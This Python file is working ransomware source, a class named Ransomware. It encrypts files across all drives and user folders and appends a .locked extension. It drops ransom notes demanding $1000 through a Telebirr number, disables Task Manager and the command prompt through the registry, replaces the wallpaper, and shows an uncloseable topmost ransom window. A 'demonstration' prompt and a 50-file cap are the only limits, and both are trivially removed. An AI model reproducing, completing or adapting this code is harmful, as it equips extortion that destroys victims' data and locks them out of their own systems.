import os
import base64
from cryptography.fernet import Fernet
from tkinter import Tk, Label, Entry, Button, messagebox, Text, Scrollbar, END
import platform
from datetime import datetime
import sys
import shutil
import winreg
import subprocess
import ctypes
import tempfile
import getpass

class Ransomware:
    def __init__(self):
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
        self.encrypted_files = []
        self.file_types = ['.txt', '.doc', '.docx', '.pdf', '.jpg', '.png', '.mp3', '.mp4', '.zip', '.rar',
                          '.ppt', '.pptx', '.xls', '.xlsx', '.csv', '.xml', '.json', '.html', '.css', '.js',
                          '.py', '.java', '.c', '.cpp', '.h', '.hpp', '.m', '.mpp', '.swift', '.rb', '.php',
                          '.pl', '.sh', '.bat', '.ps1', '.cmd', '.cfg', '.ini', '.log', '.dll', '.exe', '.so',
                          '.dylib', '.a', '.o', '.lib', '.aac', '.flac', '.m4a', '.mp3', '.ogg', '.wav', '.wma',
                          '.avi', '.flv', '.m4v', '.mov', '.mp4', '.mpeg', '.mpg', '.wmv', '.3gp', '.mkv',
                          '.srt', '.vob', '.iso', '.img', '.bin', '.dat', '.db', '.bak', '.tar', '.gz', '.bz2',
                          '.7z', '.zip', '.rar', '.dmg']

        self.root_dir = self.get_root_directories()
        self.payment_address = "xxxxxxxxxx"  # Telebirr number
        self.ransom_amount = "$1000"
        self.exe_name = "system_security.exe"
        self.hidden_folder = os.path.join(tempfile.gettempdir(), "SystemSecurity")
        self.payment_confirmed = False
        self.decryption_successful = False
        self.original_wallpaper = None

        # Create hidden folder for key storage
        if not os.path.exists(self.hidden_folder):
            os.makedirs(self.hidden_folder)
            self.mark_folder_as_system(self.hidden_folder)

    def mark_folder_as_system(self, folder_path):
        """Mark folder as system and hidden (Windows only)"""
        if platform.system() == 'Windows':
            try:
                # Set folder attributes to hidden and system
                ctypes.windll.kernel32.SetFileAttributesW(folder_path, 0x4 | 0x2)
            except:
                pass

    def get_root_directories(self):
        """Get root directories to start encryption from"""
        dirs = []
        if platform.system() == 'Windows':
            # Get all drive letters
            for drive in range(65, 91):  # A-Z
                drive_letter = chr(drive) + ":\\"
                if os.path.exists(drive_letter):
                    dirs.append(drive_letter)

            # Add user directories
            user_profile = os.environ.get('USERPROFILE', '')
            if user_profile:
                dirs.extend([
                    os.path.join(user_profile, 'Desktop'),
                    os.path.join(user_profile, 'Documents'),
                    os.path.join(user_profile, 'Downloads'),
                    os.path.join(user_profile, 'Pictures'),
                    os.path.join(user_profile, 'Music'),
                    os.path.join(user_profile, 'Videos')
                ])
        else:
            dirs = ['/home', '/', '/mnt', '/media', '/opt', '/srv', '/usr', '/var',
                   '/etc', '/lib', '/bin', '/sbin', '/root']

        return dirs

    def generate_key(self):
        """Generate and save encryption key"""
        key_path = os.path.join(self.hidden_folder, 'encryption_key.key')
        with open(key_path, 'wb') as key_file:
            key_file.write(self.key)
        return self.key

    def encrypt_file(self, file_path):
        """Encrypt a single file"""
        try:
            with open(file_path, 'rb') as file:
                file_data = file.read()
                encrypted_data = self.cipher.encrypt(file_data)

            with open(file_path, 'wb') as file:
                file.write(encrypted_data)

            # Change file extension to mark as encrypted
            new_path = file_path + ".locked"
            os.rename(file_path, new_path)
            self.encrypted_files.append(new_path)
            return True
        except Exception as e:
            print(f"Error encrypting {file_path}: {str(e)}")
            return False

    def decrypt_file(self, file_path, key):
        """Decrypt a single file"""
        try:
            cipher = Fernet(key)
            # Remove the .locked extension first
            if file_path.endswith(".locked"):
                original_path = file_path[:-7]
            else:
                original_path = file_path

            with open(file_path, 'rb') as file:
                encrypted_data = file.read()
                decrypted_data = cipher.decrypt(encrypted_data)

            with open(original_path, 'wb') as file:
                file.write(decrypted_data)

            # Remove the encrypted file
            os.remove(file_path)
            return True
        except Exception as e:
            print(f"Error decrypting {file_path}: {str(e)}")
            return False

    def scan_and_encrypt(self):
        """Scan directories and encrypt files"""
        max_files = 50  # Limit number of files to encrypt for demo purposes
        encrypted_count = 0

        for root_dir in self.root_dir:
            if encrypted_count >= max_files:
                break

            try:
                for root, _, files in os.walk(root_dir):
                    if encrypted_count >= max_files:
                        break

                    for file in files:
                        if encrypted_count >= max_files:
                            break

                        file_path = os.path.join(root, file)
                        if any(file_path.lower().endswith(ext) for ext in self.file_types):
                            if self.encrypt_file(file_path):
                                encrypted_count += 1
            except PermissionError:
                # Skip directories we don't have permission to access
                continue
            except Exception as e:
                print(f"Error scanning {root_dir}: {str(e)}")
                continue

        self.generate_key()
        self.create_ransom_note()
        self.display_ransom_note()
        self.block_system()

    def create_ransom_note(self):
        """Create a ransom note file in multiple locations"""
        note_content = f"""YOUR FILES HAVE BEEN ENCRYPTED!

All your personal files have been encrypted with a unique key.
To recover your files, you must pay {self.ransom_amount} to:
Telebirr: {self.payment_address}

After payment, send the transaction ID to: attacker@email.com
You will receive the decryption key within 24 hours.

Any attempt to restore files without the key will result in permanent data loss.

Files encrypted: {len(self.encrypted_files)}
Date of encryption: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

DO NOT TURN OFF YOUR COMPUTER!
"""

        # Save to multiple locations
        locations = [
            os.path.join(os.path.expanduser('~'), 'Desktop', 'READ_ME_TO_RESTORE_FILES.txt'),
            os.path.join(os.path.expanduser('~'), 'Documents', 'READ_ME_TO_RESTORE_FILES.txt'),
            os.path.join(os.path.expanduser('~'), 'Downloads', 'READ_ME_TO_RESTORE_FILES.txt'),
            os.path.join(os.path.expanduser('~'), 'READ_ME_TO_RESTORE_FILES.txt'),
            os.path.join('C:\\', 'READ_ME_TO_RESTORE_FILES.txt') if platform.system() == 'Windows' else '/READ_ME_TO_RESTORE_FILES.txt'
        ]

        for location in locations:
            try:
                with open(location, 'w') as note:
                    note.write(note_content)
            except:
                continue

    def verify_and_decrypt(self, key_entry, window):
        """Verify the entered key and decrypt files if correct"""
        entered_key = key_entry.get().strip()

        if not entered_key:
            messagebox.showerror("Error", "Please enter the decryption key")
            return

        try:
            # Try to load the key from our hidden location first
            key_path = os.path.join(self.hidden_folder, 'encryption_key.key')
            if os.path.exists(key_path):
                with open(key_path, 'rb') as key_file:
                    original_key = key_file.read()

                # Compare with entered key (base64 encoded)
                if entered_key == original_key.decode():
                    self.decrypt_all_files(original_key, window)
                    return

            # If not found in hidden location, try the entered key directly
            key_bytes = entered_key.encode()
            self.attempt_decryption(key_bytes, window)

        except Exception as e:
            messagebox.showerror("Error", f"Invalid decryption key. Please try again.\nError: {str(e)}")

    def attempt_decryption(self, key_bytes, window):
        """Attempt decryption with the provided key"""
        if not self.encrypted_files:
            messagebox.showerror("Error", "No encrypted files found")
            return

        # Try to decrypt a sample file to verify the key
        sample_file = self.encrypted_files[0]
        temp_file = sample_file + ".temp"

        try:
            shutil.copy2(sample_file, temp_file)
            cipher = Fernet(key_bytes)

            with open(temp_file, 'rb') as file:
                encrypted_data = file.read()
                decrypted_data = cipher.decrypt(encrypted_data)

            os.remove(temp_file)
            self.decrypt_all_files(key_bytes, window)

        except Exception as e:
            os.remove(temp_file) if os.path.exists(temp_file) else None
            messagebox.showerror("Error", "Invalid decryption key. Please try again.")

    def decrypt_all_files(self, key_bytes, window):
        """Decrypt all files with the verified key"""
        success_count = 0
        cipher = Fernet(key_bytes)

        for file_path in self.encrypted_files:
            try:
                if self.decrypt_file(file_path, key_bytes):
                    success_count += 1
            except Exception as e:
                print(f"Failed to decrypt {file_path}: {str(e)}")
                continue

        self.decryption_successful = True
        messagebox.showinfo("Success", f"Successfully decrypted {success_count} of {len(self.encrypted_files)} files!")

        # Clean up
        window.destroy()
        self.restore_system()

    def block_system(self):
        """Block system functionality"""
        if platform.system() == 'Windows':
            try:
                # Disable Task Manager
                winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System")
                registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_WRITE)
                winreg.SetValueEx(registry_key, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
                winreg.CloseKey(registry_key)

                # Change wallpaper
                self.change_wallpaper()

                # Disable command prompt
                winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\Policies\Microsoft\Windows\System")
                registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Policies\Microsoft\Windows\System", 0, winreg.KEY_WRITE)
                winreg.SetValueEx(registry_key, "DisableCMD", 0, winreg.REG_DWORD, 2)
                winreg.CloseKey(registry_key)

            except Exception as e:
                print(f"Error blocking system: {str(e)}")

    def change_wallpaper(self):
        """Change desktop wallpaper to ransom note"""
        if platform.system() == 'Windows':
            try:
                # Create a simple image with ransom note
                from PIL import Image, ImageDraw, ImageFont
                import io

                img = Image.new('RGB', (800, 600), color=(0, 0, 0))
                d = ImageDraw.Draw(img)

                try:
                    font = ImageFont.truetype("arial.ttf", 24)
                except:
                    font = ImageFont.load_default()

                message = f"YOUR FILES ARE ENCRYPTED!\nPay {self.ransom_amount} to {self.payment_address}\nSend transaction ID to attacker@email.com"
                d.text((10, 10), message, fill=(255, 0, 0), font=font)

                # Save to temp file
                wallpaper_path = os.path.join(self.hidden_folder, 'wallpaper.bmp')
                img.save(wallpaper_path, 'BMP')

                # Set as wallpaper
                ctypes.windll.user32.SystemParametersInfoW(20, 0, wallpaper_path, 0)

            except ImportError:
                print("PIL not available for wallpaper change")
            except Exception as e:
                print(f"Error changing wallpaper: {str(e)}")

    def restore_system(self):
        """Restore system functionality after successful decryption"""
        if platform.system() == 'Windows':
            try:
                # Re-enable Task Manager
                registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_WRITE)
                winreg.SetValueEx(registry_key, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
                winreg.CloseKey(registry_key)

                # Re-enable command prompt
                registry_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Policies\Microsoft\Windows\System", 0, winreg.KEY_WRITE)
                winreg.SetValueEx(registry_key, "DisableCMD", 0, winreg.REG_DWORD, 0)
                winreg.CloseKey(registry_key)

                # Restore original wallpaper if we saved it
                if self.original_wallpaper:
                    ctypes.windll.user32.SystemParametersInfoW(20, 0, self.original_wallpaper, 0)

                # Restart explorer.exe
                subprocess.Popen(["taskkill", "/f", "/im", "explorer.exe"])
                subprocess.Popen(["explorer.exe"])

            except Exception as e:
                print(f"Error restoring system: {str(e)}")

    def display_ransom_note(self):
        """Display ransom note in a GUI window with key input"""
        def on_closing():
            if not self.decryption_successful:
                messagebox.showwarning("Warning", "Closing this window will not decrypt your files!\nYou must enter the decryption key to recover your files.")
                return  # Prevent window from closing

        try:
            root = Tk()
            root.title("YOUR FILES HAVE BEEN ENCRYPTED!")
            root.geometry("700x500")
            root.attributes("-topmost", True)
            root.protocol("WM_DELETE_WINDOW", on_closing)

            # Make window always stay on top
            root.lift()
            root.attributes('-topmost', True)

            # Ransom note content
            note_content = f"""YOUR FILES HAVE BEEN ENCRYPTED!

All your personal files have been encrypted with a unique key.
To recover your files, you must pay {self.ransom_amount} to:
Telebirr: {self.payment_address}

After payment, send the transaction ID to: attacker@email.com
You will receive the decryption key within 24 hours.

Any attempt to restore files without the key will result in permanent data loss.

Files encrypted: {len(self.encrypted_files)}
Date of encryption: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

DO NOT TURN OFF YOUR COMPUTER!
"""

            # Create text widget for ransom note with scrollbar
            text_frame = Text(root, height=15, width=80, wrap='word', padx=10, pady=10)
            text_frame.insert(END, note_content)
            text_frame.config(state='disabled')
            text_frame.pack()

            scrollbar = Scrollbar(root, command=text_frame.yview)
            scrollbar.pack(side='right', fill='y')
            text_frame.config(yscrollcommand=scrollbar.set)

            # Create frame for key input
            key_frame = Label(root, text="Enter decryption key you received after payment:", padx=10, pady=5)
            key_frame.pack()

            key_entry = Entry(root, width=50, show="*")
            key_entry.pack(pady=5)

            # Create decrypt button
            decrypt_button = Button(
                root,
                text="DECRYPT FILES",
                command=lambda: self.verify_and_decrypt(key_entry, root),
                bg="green",
                fg="white",
                width=20,
                height=2
            )
            decrypt_button.pack(pady=10)

            # Add instructions
            instructions = Label(
                root,
                text="1. Pay the ransom to the Telebirr number above\n2. Send your transaction ID to attacker@email.com\n3. You will receive a decryption key\n4. Enter the key above and click DECRYPT FILES",
                padx=10,
                pady=5,
                justify='left'
            )
            instructions.pack()

            # Add warning
            warning = Label(
                root,
                text="WARNING: Any attempt to remove this software or restore files without the key\nwill result in permanent data loss!",
                fg="red",
                padx=10,
                pady=5
            )
            warning.pack()

            root.mainloop()

        except Exception as e:
            print(f"Error displaying ransom note: {str(e)}")

    def on_closing(self):
        """Handle window closing attempt"""
        if not self.decryption_successful:
            messagebox.showwarning("Warning", "You must enter the decryption key to recover your files!")
            return
        sys.exit(0)

if __name__ == "__main__":
    # Check if we're already running
    if platform.system() == 'Windows':
        import psutil
        current_pid = os.getpid()
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'] == sys.argv[0] and proc.info['pid'] != current_pid:
                sys.exit(0)

    # Check for admin privileges
    if platform.system() == 'Windows':
        try:
            import ctypes
            if not ctypes.windll.shell32.IsUserAnAdmin():
                messagebox.showerror("Error", "This program requires administrator privileges")
                sys.exit(1)
        except:
            pass

    ransomware = Ransomware()

    # For demo purposes, we'll show a warning first
    if messagebox.askyesno("WARNING", "This is a demonstration of ransomware behavior.\n"
                                     "It will encrypt a limited number of files (max 50).\n"
                                     "The files can be recovered with the correct key.\n\n"
                                     "Do you want to continue?"):
        ransomware.scan_and_encrypt()
    else:
        sys.exit(0)
